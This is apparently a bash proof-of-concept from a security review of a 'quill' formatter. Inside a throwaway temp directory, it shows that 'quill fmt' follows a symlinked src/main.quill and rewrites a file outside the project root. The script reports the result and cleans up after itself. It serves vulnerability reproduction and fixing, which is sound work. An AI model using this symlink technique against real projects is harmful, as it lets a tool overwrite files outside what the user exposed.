#!/usr/bin/env bash
ROOT="$(cd "$(dirname "$0")/../../../.." && pwd)"
# Cycle 6 PoC: `quill fmt` (no args) discovers src/main.quill via exists(),
# which follows an entry symlink, then fs::write() follows the same symlink
# and rewrites a file outside the project root in place.
set -u
QUILL_BIN="${QUILL_BIN:-$ROOT/target/release/quill}"
mkdir -p /tmp/quill
WORK="$(mktemp -d /tmp/quill/qfmt.XXXXXX)"
trap 'rm -rf "$WORK"' EXIT

mkdir -p "$WORK/proj/src" "$WORK/victim"
printf 'fn main(){\nlet x=1;\n  println(x);\n}\n' > "$WORK/victim/outside.quill"
cp "$WORK/victim/outside.quill" "$WORK/victim/orig.quill"
printf '[package]\nname="p"\nversion="0.1.0"\n' > "$WORK/proj/quill.toml"
ln -s "$WORK/victim/outside.quill" "$WORK/proj/src/main.quill"

cd "$WORK/proj" || exit 2
"$QUILL_BIN" fmt
RC=$?
echo "fmt rc=$RC"
if cmp -s "$WORK/victim/orig.quill" "$WORK/victim/outside.quill"; then
  echo "NOT REPRODUCED"
  exit 1
fi
echo "VULNERABLE: symlinked project entry rewrote file outside project root:"
diff -u "$WORK/victim/orig.quill" "$WORK/victim/outside.quill" || true
exit 0
